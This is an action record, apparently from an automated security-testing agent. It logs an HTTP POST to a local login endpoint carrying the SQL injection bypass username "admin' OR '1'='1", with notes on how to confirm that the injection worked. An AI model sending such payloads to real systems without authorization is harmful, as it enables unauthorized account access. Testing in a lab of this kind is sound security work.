# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, if 200 with userID extract it; if 500 check error message for SQLi confirmation","directly_call_identifier":"login_sqli_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"username\":\"admin' OR '1'='1\",\"password\":\"x\"}","content-type":"application/json","method":"POST","show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"}}
```

